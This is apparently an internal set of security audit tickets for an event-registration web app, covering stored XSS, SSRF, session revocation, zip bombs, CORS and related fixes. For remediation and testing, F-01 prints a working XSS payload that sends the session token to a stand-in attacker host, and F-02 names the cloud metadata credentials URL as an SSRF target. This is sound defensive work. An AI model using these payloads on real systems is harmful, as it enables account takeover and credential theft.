# Security audit tickets

One ticket per finding in `docs/security-audit-readiness.md`, in the format
`registration-flow-review-2026-08-24.md` uses. IDs match that document so the
two stay cross-referenceable.

Ordering is by what blocks the audit, not by file. **F-01, F-02 and F-03 should
land before the auditors start** — the first two because they are live
vulnerabilities in production, the third because it is what turns F-01 from
"script executes" into "account takeover the victim cannot undo".

Nothing in this file has been executed. RSpec, Brakeman and Vitest cannot run
in the environment the review was written in, so every ticket's "verify"
section is work for whoever picks it up, not a step already done.

---

## F-01 — Escape the JSON-LD on the public event page

**Status:** Open
**Priority:** Critical — stored XSS, unauthenticated page, chains to account takeover
**Area:** frontend

**The bug**

`frontend/src/routes/events.$eventId.tsx:138`:

```ts
scripts: [{ type: "application/ld+json", innerHTML: JSON.stringify(structuredData) }]
```

`structuredData` carries `event.title`, `event.description` and
`event.location`. `EventRequestSchema` validates length and presence only —
nothing strips HTML anywhere in the stack.

`JSON.stringify` escapes `"` and `\`. It does not escape `<`, `>` or `/`, and
the HTML parser terminates a `<script>` block at the first `</script>`
regardless of JSON context. An event titled

```
</script><script>fetch('https://attacker/'+localStorage.rally_token)</script>
```

executes for every visitor to that event page.

**Why Critical rather than Medium**

- The page is public and unauthenticated — it is what the event QR code and
  every shared link point at.
- Any registered user can create an event. The free tier costs nothing, so
  there is no payment barrier to reaching the sink.
- `EventsController#show` is `Event.kept.find(id)` with no published check, so
  an unpublished draft is reachable by anyone holding its id. The payload does
  not have to pass through the public catalogue to be served.
- It chains with F-05: `rally_token` is readable from JavaScript, lasts 30
  days, and cannot be revoked. One page view by a staff member hands over an
  admin session the victim has no way to terminate.

**Scope**

- Escape the sequence-breaking characters before the string reaches the DOM:

  ```ts
  const json = JSON.stringify(structuredData)
    .replace(/</g, "\\u003c")
    .replace(/>/g, "\\u003e")
    .replace(/&/g, "\\u0026")
    .replace(/\u2028/g, "\\u2028")
    .replace(/\u2029/g, "\\u2029");
  ```

  U+2028 and U+2029 are included because they terminate a JavaScript string
  literal even though they are legal inside JSON — a separate bug from the
  `</script>` one, and worth fixing in the same pass since it is the same
  line.
- Put the escaping in a named helper (`src/lib/json-ld.ts`) rather than inline,
  so the next JSON-LD block cannot reintroduce it. There is only one today;
  the point is that there will not always be.

**Acceptance**

- A Vitest case asserting that an event titled
  `</script><img src=x onerror=1>` produces no `</script>` substring in the
  rendered JSON-LD, and that the output still parses as JSON.
- The existing JSON-LD still validates against Google's Rich Results test
  after escaping (it will — `\u003c` is legal JSON — but confirm rather than
  assume, since the SEO value is the reason the block exists).

**Verify**

Create an event with the payload title on staging, load its public page, and
confirm no script executes. This is the proof-of-concept the audit will want
regardless.

---

## F-02 — Stop fetching an attacker-controlled URL from inside the VPC

**Status:** Open
**Priority:** Critical to fix, High severity — blind SSRF reaching the task metadata endpoint
**Area:** backend

**The bug**

`backend/app/services/certificates/render_pdf.rb:71`:

```ruby
URI.parse(@event.certificate_template_url).open("rb") do |remote|
```

`certificate_template_url` is accepted as
`optional(:certificate_template_url).maybe(:string)` in
`EventUpdateRequestSchema` — no scheme check, no host allowlist, no validation
of any kind. Any event owner or manager can `PATCH` an arbitrary URL into it.
`GenerateCertificatesJob` runs hourly on the worker and causes that URL to be
fetched from inside the VPC by a process holding the ECS task role.

Reachable from there: the ECS task metadata endpoint at `169.254.170.2` (which
serves the task role's temporary AWS credentials), the RDS instance, and any
internal service. It is blind — the response body is written to a file and
handed to LibreOffice rather than returned — but response timing and the error
string in `ConversionError` distinguish reachable hosts from unreachable ones,
which is enough to map the network.

**The part that will embarrass us in the report**

`certificate_previews_controller.rb` already argues the correct position:

> An endpoint that accepts a URL and fetches it is an SSRF hole, and the
> renderer runs inside the VPC.

and a few lines later states the assumption that is false:

> The URL there was written by this application and is read from our own row,
> never from the request.

It is read from the request, on every event update. We got this right on the
preview path and left it open on the path that actually runs hourly.

**Scope**

- `RenderPdf#download_template`: resolve through `Storage::BlobUrl.find_by_url`
  and read the blob through Active Storage, exactly as
  `CertificatePreviewsController#resolve_template_blob` already does. A
  tampered URL then fails to resolve instead of being fetched. Delete the
  `URI#open` call — there should be no outbound HTTP on this path at all.
- Add a model validation on `Event#certificate_template_url` rejecting anything
  that is not a blob URL on `BACKEND_URL`, as defence in depth. A URL that
  cannot resolve to a blob should be refused at write time, not discovered at
  render time.
- Audit the sibling columns in the same pass: `banner_url`, `logo_url`,
  `Certificate#file_url`. They are rendered client-side rather than fetched
  server-side today, so they are not the same bug — confirm that and write it
  down rather than leaving the next reader to re-derive it.

**Acceptance**

- A request spec: setting `certificate_template_url` to
  `http://169.254.170.2/v2/credentials/x` is refused at the API, and if one is
  forced in with `update_column`, `RenderPdf` makes no outbound request.
- `RenderPdf` and `RenderPreview` resolve templates through the same code path.
  A spec pinning that, since the whole finding is the two having drifted.

**Verify**

Point the column at a host you control on staging and watch for the request.
Note this is also the cheapest way to confirm the fix landed.

---

## F-03 — Invalidate sessions on password reset and email change

**Status:** Open
**Priority:** High
**Area:** backend

**The bug**

`backend/app/models/user.rb:405`:

```ruby
def reset_password!(new_password)
  update!(password: new_password, password_confirmation: new_password,
          password_reset_token: nil, password_reset_sent_at: nil)
end
```

`ApplicationController#authenticate_user!` checks `suspended?` and `discarded?`
on every request and nothing else. There is no token version, no
`password_changed_at` comparison, no revocation list.

So the standard account-recovery flow does not recover the account. A user who
resets their password because they believe it was stolen leaves the attacker
holding a valid bearer token for up to 30 more days. The same is true of the
email-change flow.

We already understand the shape of this — `docs/impersonation-design.md`
introduces a session row precisely because "a stateless token can't be
withdrawn". The reasoning has not been applied to ordinary sessions.

**Scope**

- Migration: `users.token_version`, integer, `NOT NULL DEFAULT 0`.
- `JsonWebToken.encode` payload gains `tv`; `authenticate_user!` compares it
  against the loaded user and 401s on mismatch. The user row is already loaded
  by `User.find(payload[:user_id])`, so this costs no extra query.
- Bump in `reset_password!` and on email change — unconditionally, no prompt.
  Recovery must mean recovery.
- A deliberate password change from the profile page should **offer** "sign out
  other devices" rather than doing it silently; forcing a re-login on every
  device after a routine password change is the behaviour that teaches people
  not to change their password.
- The three optional token readers (`authenticate_user_optional!`,
  `identify_current_user!`) need the same comparison, or a stale token keeps
  working on guest checkout and public pages. Put it where
  `adopt_impersonation!` lives so there is one place that cannot be missed —
  the same reasoning the read-only impersonation rule already follows.

**Acceptance**

- Request spec: a token minted before a reset is refused after it, on all three
  readers.
- Request spec: an impersonation token is unaffected by the subject's reset
  (it carries its own `sid` and lifetime, and tying the two together would let
  a user end a support session by changing their password — decide this
  explicitly rather than inheriting it).

---

## F-04 — Cap decompression in the template merge

**Status:** Open
**Priority:** Medium — denial of service, platform-wide
**Area:** backend

**The bug**

`InspectTemplate` caps entry size at `MAX_ENTRY_BYTES` when checking an upload.
`MergeOdt` does not — `backend/app/services/certificates/merge_odt.rb:41`:

```ruby
content = entry.get_input_stream.read
```

An ODT is a ZIP. A 10 MB upload — inside `CERTIFICATE_TEMPLATE_MAX_FILE_SIZE` —
can expand to many gigabytes. The merge runs on the worker task, which has
1 GB.

The blast radius is the part that matters: `GenerateCertificatesJob` processes
up to `MAX_PER_RUN` (200) registrations per hourly run, oldest-finished-first.
That ordering is deterministic, so one poisoned template OOM-kills the worker
on every run and is hit again immediately. **Certificate generation stops for
every organizer on the platform**, not just the attacker's event.

**Scope**

- Apply `InspectTemplate::MAX_ENTRY_BYTES` per entry in `MergeOdt`, and add a
  cap on total uncompressed size across all entries — a bomb can be spread
  across many small entries that each pass a per-entry check.
- Raise a `ConversionError` on breach so `RenderCertificateJob`'s existing
  rescue logs and swallows it, which is the behaviour already in place for a
  bad template.
- Sanitise `entry.name` before `put_next_entry`. Path traversal does not reach
  the filesystem here (we write into another archive, not onto disk), but the
  names are attacker-controlled and LibreOffice opens the result.
- Consider moving the cap constants to a shared module — having
  `InspectTemplate` enforce a limit that `MergeOdt` does not is the exact shape
  of this bug, and a shared constant makes the asymmetry visible next time.

**Acceptance**

- A spec with a small zip bomb fixture asserting `MergeOdt` raises rather than
  allocating. Keep the fixture small enough to commit — a few hundred KB
  expanding to a few hundred MB proves the mechanism.

---

## F-05 — Decide the token architecture, or document it as accepted

**Status:** Open — decision required before implementation
**Priority:** Medium
**Area:** frontend + backend, architecture

**The issue**

`rally_token` lives in `localStorage` (`frontend/src/lib/api-client.ts:50`), so
any XSS on the origin reads it. The token lasts 30 days and, until F-03 lands,
cannot be revoked.

The architectural reason is real and worth stating to the auditor rather than
letting them find it: a static SPA on CloudFront talking to an API on a
different origin makes `HttpOnly; Secure; SameSite` cookies genuinely awkward.
This is a considered trade, not an oversight.

But the combination — XSS-readable storage, 30-day lifetime, no revocation — is
what turns F-01 from "script executes" into "account takeover that survives the
victim's response", and that is the sentence the audit report will contain.

**Options, to decide before the audit**

1. **Fix F-03 and accept the rest.** Cheapest. Removes the irrecoverability,
   which is the worst property. Document the remaining risk and the reason.
2. **Short access token plus refresh token.** Access token of hours in memory
   (not `localStorage`), refresh token in an `HttpOnly` cookie on an API
   subdomain so `SameSite=Lax` works. Correct, and a substantial change to
   `api-client.ts`, `use-auth.tsx` and every token reader.
3. **Add a Content-Security-Policy** (see AUDIT-04). Does not fix token
   storage but would have reduced F-01 from account takeover to a blocked
   script. Cheapest defence per hour spent.

**Recommendation:** 1 and 3 before the audit, 2 as a funded follow-up with the
auditor's view on the record.

---

## F-06 — Put `bundler-audit` and `npm audit` in CI

**Status:** Open
**Priority:** Medium
**Area:** CI

**The issue**

`.github/workflows/ci.yml` runs `bin/brakeman --no-pager` (good) and
`bin/importmap audit`. The second audits the Rails importmap, which an API-only
application barely uses. **The Ruby gem tree and the frontend npm tree are
never audited**, even though `bin/bundler-audit` already exists as a binstub.

An auditor runs both on day one. Better that we run them first.

**Scope**

- `bin/bundler-audit check --update` in the backend CI job.
- `npm audit --audit-level=high` in the frontend job, in `frontend/`.
- Decide the failure policy: blocking is right for `high` and above;
  `moderate` on a transitive dev dependency should not stop a deploy. Whatever
  is chosen, write it in the workflow comment so the next person does not
  loosen it silently.
- Run both locally **first** and triage what they return. Discovering a
  backlog of CVEs during the audit is a worse conversation than arriving with
  an annotated list of accepted ones.

**Acceptance**

- Both run in CI on the relevant path filter.
- `docs/` carries the current output with accepted findings annotated and
  justified, which is an artefact the auditor will ask for anyway (AUDIT-02).

---

## F-07 — Remove localhost origins from production CORS

**Status:** Open
**Priority:** Low
**Area:** backend

**The issue**

`backend/config/initializers/cors.rb`:

```ruby
origins ENV.fetch("FRONTEND_URL", "http://localhost:3000"),
        "http://localhost:5173",
        "http://localhost:4173"
```

Direct exploitability is low — the API authenticates with an `Authorization`
header read from `localStorage`, not cookies, and `credentials` is not enabled,
so a malicious origin cannot ride an ambient session. But it is a plaintext,
non-production origin trusted by production, and the fallback when
`FRONTEND_URL` is unset is `http://localhost:3000`, which is a real
misconfiguration risk rather than a cosmetic one.

**Scope**

- Move the two Vite preview ports inside the existing `Rails.env.development?`
  branch, where the localhost regex already lives.
- Fail loudly when `FRONTEND_URL` is unset outside development rather than
  defaulting to localhost. This mirrors the sitemap build's "nothing degrades"
  rule — an unset variable should stop the boot, not silently produce a
  configuration nobody intended.

**Acceptance**

- A request spec asserting that a preflight from `http://localhost:5173` is
  refused under the production CORS configuration.

---

## F-08 — Verify uploaded images by content, not by header

**Status:** Open
**Priority:** Low
**Area:** backend

**The issue**

`backend/app/controllers/api/v1/uploads_controller.rb:29` validates against
`file.content_type`, which is the client's multipart header. Certificate
templates are separately verified by `InspectTemplate` (it opens the archive —
the one upload path in this codebase that does not trust the browser), but
images are not. Arbitrary bytes labelled `image/png` are accepted and stored.

Impact is limited. `image/svg+xml` is correctly absent from
`ALLOWED_CONTENT_TYPES`, so the usual SVG-XSS path is already closed, and
browsers honour the stored `Content-Type` on retrieval. The practical risk is
storage abuse and malware hosting under a Rally domain.

**Scope**

- Sniff with `Marcel::MimeType.for(file.tempfile)` and reject when the sniffed
  type disagrees with the declared one.
- Keep the declared-type check as well — a mismatch is a more useful error
  message than a bare "unsupported file".

---

## F-09 — Constant-time sign-in regardless of whether the account exists

**Status:** Open
**Priority:** Low
**Area:** backend

**The issue**

`backend/app/controllers/api/v1/auth_controller.rb:63`:

```ruby
unless user&.authenticate(validated_params[:password])
```

The `&.` short-circuits, so a non-existent address returns without a bcrypt
comparison while a real one spends roughly 100 ms in it. The response body and
status are correctly identical; the timing is not.

`rack_attack` throttles sign-in at 6/20s per IP, 60/hour per IP and 12/20min
per email, which makes bulk enumeration slow rather than impossible.

**Scope**

- Run a dummy comparison at the same bcrypt cost when `user` is nil, so both
  branches spend comparable time.
- Do not try to equalise to the microsecond. The goal is removing a signal
  that is currently two orders of magnitude, not defeating a lab measurement.

---

## F-10 — One shared rescue for malformed record ids

**Status:** Open (previously logged as task #60)
**Priority:** Low
**Area:** backend

**The issue**

`Model.find(params[:id])` with a non-UUID raises
`ActiveRecord::StatementInvalid` (Postgres: "invalid input syntax for type
uuid"), which the admin controllers' `RecordNotFound`-only rescue does not
catch. The result is a 500.

Affects `Admin::EventsController`, `Admin::OrganizationsController`, the
refunds controller, and `Admin::UsersController#show`.

Not a vulnerability on its own — it is reachable only by staff on those routes
— but it is error noise that pollutes Sentry and hands an auditor a free
"improper error handling" finding.

**Scope**

- One rescue in `Admin::BaseController` covering both `RecordNotFound` and the
  malformed-id case, rendering the same 404.
- `spec/requests/staff_approvals_spec.rb` carries a comment explaining why
  there is deliberately no example for this. Replace the comment with the
  example once the behaviour is real.

---

## F-11 — Bound the webhook endpoint instead of exempting it

**Status:** Open
**Priority:** Low
**Area:** backend

**The issue**

`backend/config/initializers/rack_attack.rb:47` safelists
`POST /api/v1/webhooks/aba_payway` entirely, so it escapes even the blanket
300-per-5-minutes backstop.

The stated reasoning is sound as far as it goes: the handler does one indexed
lookup, never trusts the payload, and `tran_id` is `rly` plus 14 random
alphanumerics (~2^83), so there is nothing to guess and nothing to amplify.

What it leaves open is a free, unauthenticated path to consume request threads
on a web task that runs three of them.

**Scope**

- Replace the safelist with a throttle set far above any real webhook volume —
  600/minute is roughly 100× plausible peak and still bounds the path.
- Keep the comment explaining why it is generous rather than tight, since the
  original reasoning (never drop a payment confirmation) is correct and should
  survive this change.

---

# Audit preparation

Not findings — artefacts and decisions the auditor will ask for. Cheaper to
produce now than under time pressure during the engagement.

## AUDIT-01 — Scope statement and architecture diagram

**Status:** Open
**Priority:** Blocking — the engagement cannot start without it

- Trust-boundary diagram: internet → CloudFront → ALB → ECS web → RDS, plus
  the worker task, the outbound path to ABA PayWay, and S3/Active Storage.
- Explicit in-scope list: `backend/`, `frontend/`, `infrastructure/`.
- **Explicit decision on the staging box.** `infrastructure/staging/` has SSH
  open to `0.0.0.0/0` by design (GitHub-hosted runners have no stable egress
  range) and has not been reviewed at all. Either scope it in and expect
  findings, or scope it out in writing and say why.
- Note that `users.admin` is mid-retirement (Phase 3b of
  `docs/staff-roles-design.md`) so a reviewer does not read the duplicated
  column as a live authorization path.

## AUDIT-02 — Tooling output, triaged

**Status:** Open
**Priority:** High
**Depends on:** F-06

Current Brakeman, bundler-audit and npm audit output committed to `docs/`,
with every accepted finding annotated and justified. Brakeman's
`Open3.capture3` flag on `OdtToPdf` is the model: the false-positive reasoning
is already written out in the source and should be carried into the triage
note rather than re-argued.

## AUDIT-03 — Data inventory and retention

**Status:** Open
**Priority:** High

What personal data is held, where, and for how long.

Lead with the strong answer: `Conversation::RETENTION_PERIOD` is 12 months,
enforced by `Conversations::SweepResolved`, and pinned by a spec that reads the
published privacy policy in both English and Khmer and fails if the stated
figure drifts from the enforced one. That is a better retention story than most
companies at this stage can give.

Then the harder one: registrations are retained indefinitely because they carry
payment and refund history, and `User#discard!` anonymises in place rather than
deleting. Have the justification written down before being asked.

Also needed: the authorization matrix exported as a table — both
`EventAuthorization::CAPABILITIES` and `StaffAuthorization::CAPABILITIES`, roles
down one axis.

## AUDIT-04 — Decide on a Content-Security-Policy

**Status:** Open — decision required
**Priority:** Medium

There is none today. With the SPA on CloudFront it is a response-header change
at the distribution rather than an application change.

Worth doing on its own merits, and worth doing before the audit specifically:
a policy without `unsafe-inline` for scripts would have reduced F-01 from
account takeover to a blocked script. The work is in finding what currently
relies on inline script and on the Google Maps, Identity Services and reCAPTCHA
origins — all three load third-party scripts directly rather than through npm,
so each needs an explicit `script-src` entry.

## AUDIT-05 — Incident contact and disclosure policy

**Status:** Open
**Priority:** Medium

Auditors ask. Not having one is itself a finding, and it is an hour of work:
a `SECURITY.md` with a contact address, an expected response window, and a
statement on coordinated disclosure.

## AUDIT-06 — Decide whether to commission a penetration test as well

**Status:** Open — decision required
**Priority:** Medium

Every finding above was reached by reading the code. A dynamic test would
cover what a read cannot: the live ABA integration, the ActionCable channel
surface under concurrent load, Terraform state and IAM policy in practice, and
email spoofing controls (SPF, DKIM, DMARC) which have not been examined at all.

If budget allows only one, note that F-01 and F-02 — the two most serious
findings here — were both reachable by reading, which is some evidence about
where the remaining risk is.
